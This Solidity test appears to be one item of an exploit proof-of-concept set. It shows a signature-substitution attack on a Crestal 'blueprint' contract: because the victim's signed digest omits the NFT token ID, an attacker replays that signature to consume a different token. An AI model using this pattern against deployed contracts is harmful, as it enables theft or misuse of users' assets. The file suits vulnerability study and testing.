// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L14_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    bytes32 constant PROJECT_ID = keccak256("project-l14");
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "app.crestal.network";
    uint256 constant INTENDED_TOKEN = 1;
    uint256 constant SUBSTITUTED_TOKEN = 2;

    address victim;
    address attacker;
    MockERC721 nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        _setup();
        _directPathRejected();

        bytes memory sig = _signature();
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            PROJECT_ID,
            PROPOSAL,
            address(0),
            SERVER_URL,
            sig,
            SUBSTITUTED_TOKEN
        );

        bool ok = _bypass("substitutedTokenIdWithSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(uint256(blueprint.nftTokenIdMap(SUBSTITUTED_TOKEN)), 2, "substituted token not consumed");
    }

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        nft = new MockERC721();
        nft.mint(victim, INTENDED_TOKEN);
        nft.mint(victim, SUBSTITUTED_TOKEN);
        blueprint.setNFTContractAddress(address(nft));
    }

    function _directPathRejected() private {
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                PROJECT_ID,
                PROPOSAL,
                address(0),
                SERVER_URL,
                SUBSTITUTED_TOKEN
            )
        );
        assertFalse(ok, "direct path should reject attacker");
    }

    function _signature() private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
